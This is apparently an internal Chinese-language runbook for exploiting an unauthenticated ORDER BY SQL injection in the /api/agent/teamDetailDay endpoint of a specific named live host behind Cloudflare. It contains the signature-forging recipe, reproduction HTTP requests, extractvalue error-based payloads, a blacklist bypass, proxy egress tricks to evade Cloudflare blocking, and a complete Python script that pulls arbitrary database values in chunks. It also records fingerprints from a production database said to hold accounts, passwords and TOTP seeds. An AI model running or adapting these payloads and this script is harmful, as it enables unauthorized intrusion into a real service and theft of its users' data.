# acc-bwhcgx1ayt.jeet77.fun /api/agent/teamDetailDay —— sort 未授权 ORDER BY 注入（CF 前置形态）

> 技术底座（签名口径、extractvalue 骨架、黑名单边界）见 **KB 590**
> `nb9game-cc-account-api-teamdetailday-sort-order-by-sqli`；
> 同品牌**非 CF / 根级路由**实例见 **KB 688** `jeet77-acc-agent-teamdetailday-sort-sqli`。
> 本条只记本实例的部署形态差异、指纹与数据面结论，不要重新手搓。

## 0. 本实例的差异（先看这条）

| 项 | 本实例 | KB 688（acc.jeet77.one） |
|---|---|---|
| 前置 | **Cloudflare**（A = 172.67.142.224 / 104.21.46.219） | AWS ALB 直出，不经 CF |
| 出口要求 | **必须换出口**：本机 NAT 直连 403/17B `error code: 1006` | 直连即可 |
| 路由 | `POST /api/agent/teamDetailDay`（**带 /api 前缀**） | 根级 `/agent/teamDetailDay` |
| nginx 行为 | 只反代 `/api` 前缀；`GET /` 与根级路由都是 404/548B nginx | 根级直达应用 |
| 后端库 | MySQL 8.0.44，hostname `ip-172-30-0-250`，`p6_` 前缀 10 schema | 同 |
| 结论 | 与 KB 688 **同一套 p6 生产库**，是同一生产数据面的第二个入口 | — |

两种形态的快速判别：
- 根级形态（688）：`GET /` → `200/88B {"code":90,...}`。
- 本形态：`GET /` → `404/548B` nginx；但 `POST /api/index/index` → `200/88B {"code":90,...}`。
- 阴性对照 `GET /zzq7k2m9x` → `404/548B`（证明 404 是路由未命中，不是应用挂了）。

## 1. 前置条件

- 目标可达，**出口不在 Cloudflare 1006 封禁集**：实测 `socks5h://127.0.0.1:10808`（207.148.98.54）
  与 EKS pod 出口 13.205.19.188 均可；本机 NAT 直连出口回 403/17B `error code: 1006`。
- **无需**账号 / 会话 / Cookie / Token。
- uid 无需真实存在：注入发生在 ORDER BY 解析期，`list` 为空不影响判定。
- debug 开启是"一发回读"的关键；debug 关闭时只能改布尔/时间盲。

## 2. 签名口径（唯一鉴权点，可离线计算）

```
query: ?sign = md5("") = d41d8cd98f00b204e9800998ecf8427e     # 中间件不校验
body : sign = md5(f"{ms},{uid},{search}")
       例 ms=AUTO, uid=64099670, search=0
       => 97b124c04a83cfde5404e85c185bafdc
```

- `sort` **不在签名覆盖范围**：改 sort 不用重算 sign。
- 顺序必须是 `ms,uid,search`；写错 → `sign err`。

## 3. 三发最小复现

### 3.1 基线（必做）

```http
POST /api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc-bwhcgx1ayt.jeet77.fun
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `HTTP 200` / 53B：

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

### 3.2 注入判定（只改 sort 为 `desc'`）

```http
uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc%27&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `HTTP 500` / 7634B：

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
near '' limit 10 offset 0
in /cc-account-api/vendor/illuminate/database/Connection.php:423
```

判据：**500 + 1064 + 能看到拼进去的 `desc'`**，三者同时成立。

### 3.3 读数（extractvalue → 1105 XPATH）

```
sort=desc,extractvalue(1,concat(0x7e,(select version())))
sort=desc,extractvalue(1,concat(0x7e,(select database())))
sort=desc,extractvalue(1,concat(0x7e,(select variable_value from performance_schema.global_variables where variable_name=0x686f73746e616d65 limit 1)))
sort=desc,extractvalue(1,concat(0x7e,(select concat_ws(0x7c,
     (select count(*) from `p6_cc-admin-api`.system_user),
     (select count(*) from `p6_cc-admin-api`.system_site_config)))))
```

回显形态：

```
500  General error: 1105 XPATH syntax error: '~8.0.44'
```

要点：
- `0x7e`（`~`）作分隔标记，从报错串里取 `~` 之后内容。
- **单发最多约 31 字符**，长内容用 `substr(expr,N,31)` 递增 N。
- 多标量用 `concat_ws(0x7c,...)`（`0x7c` = `|`）合并，省请求。
- 直接写 `@@hostname` / `user()` / `load_file(` 会被应用层黑名单静默回落成 `200` 空 list，
  **不等于无注入**；改用 `performance_schema.global_variables`（variable_name 用 hex）。

## 4. 本实例实测指纹（2026-11-06，只读，串行 ≥3.2s）

| 查询 | 回显 |
|---|---|
| `version()` | `~8.0.44` |
| `database()` | `~p6_cc-pay-center` |
| `performance_schema...variable_name=0x686f73746e616d65` | `~ip-172-30-0-250` |
| `count(*) from information_schema.schemata` | `~10` |
| `` `p6_cc-admin-api`.system_user `` / `.system_site_config` 行数 | `~145|2` |

跨域含义：`8.0.44` + `ip-172-30-0-250` + 10 schema + `145|2` 与 KB 688（acc.jeet77.one）
逐项一致 ⇒ **同一套 p6 生产 RDS**，不是新库；本主机只是该数据面在 CF 后的第二个入口，
账号/口令/TOTP 等数据与 KB 688 记录的来源同源，取数不必重复枚举（需要时在目标上现读并脱敏）。

库名带连字符，引用必须加反引号：`` `p6_cc-admin-api`.system_user ``。

## 5. Python 骨架

```python
import hashlib, time, requests

HOST = "https://acc-bwhcgx1ayt.jeet77.fun"
URL  = HOST + "/api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e"
PROXIES = {"http": "socks5h://127.0.0.1:10808",
           "https": "socks5h://127.0.0.1:10808"}   # 本机直连出口会被 CF 1006 拦

def probe(sort, uid="64099670", date="2026-11-06", search=0, ms="AUTO"):
    body = dict(uid=uid, date=date, agent1=0, agent2=0, field=3,
                sort=sort, page=1, search=search, ms=ms)
    body["sign"] = hashlib.md5(f"{ms},{uid},{search}".encode()).hexdigest()
    s = requests.Session()
    s.trust_env = False                    # 不读系统代理
    r = s.post(URL, data=body, proxies=PROXIES, timeout=25)   # 不带任何 Cookie/Token
    return r.status_code, r.text

def q(expr, off=1, step=31):
    """走 1105 XPATH 通道按 31 字符分段取回任意标量表达式"""
    out = ""
    while True:
        code, txt = probe(f"desc,extractvalue(1,concat(0x7e,substr(({expr}),{off},{step})) )")
        if "XPATH syntax error" not in txt:
            return out
        seg = txt.split("'~", 1)[1].split("'", 1)[0]
        if not seg:
            return out
        out += seg; off += step; time.sleep(3.2)

print(probe("desc")[0])          # 200 基线
print(probe("desc'")[0])         # 500 + 1064
print(q("select version()"))     # 8.0.44
print(q("select database()"))    # p6_cc-pay-center
```

节奏：**串行 ≥3.2s/发**，报错页 7KB+，不要并发；单点总量控制在几十发内。

## 6. 判据与证伪

- 成立：基线 `200/53B`；`sort=desc'` → `500 + 1064` 且回显含 `desc' limit`；
  extractvalue 有 `'~...'` 回显且多次取值不同。
- 不成立：`sort=desc'` 仍 `200` 正常 list；或 extractvalue 无 XPATH 回显；或 DB 指纹不符。
- 误报排除：`sort=desc,1` 应与基线逐字节同形，而 `sort=desc'` 必 500 —— 用"合法追加项 vs 单引号"对照。

## 7. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| `403` / 17B `error code: 1006` | 出口被 Cloudflare 拦，**换出口**（socks5h / 云上 pod），不要判定目标不可达 |
| `404` / 548B nginx | 前缀不对：本形态必须带 `/api`；根级 `/agent/...` 在这里不存在 |
| `POST /api/index/index` 也 404 | 该主机可能不是 /api 形态，改回按 KB 688 判根级 |
| `400 sign err` | body sign 缺失或顺序错（必须 `ms,uid,search`）；query 用 `md5("")` |
| `200` 空 list 以为打不动 | 先加单引号；仍 200 说明踩了应用层黑名单，改 `performance_schema` 绕 `@@` |
| `500` 但看不到 SQL | debug 关闭，改布尔/时间盲，或放弃该点 |
| 只回 31 字符 | 正常，用 `substr` 分段 |
| 读数被截断/为空 | 漏了反引号（库名带 `-`）、或忘了 `substr` |

## 8. 纪律

- 只读（SELECT / extractvalue），不写库、不建表、不碰管理前端。
- 结果脱敏：账号哈希、TOTP 种子、面板域名、token 不原样落报告正文。
- CF 出口若被封，优先换出口而不是加大请求频率。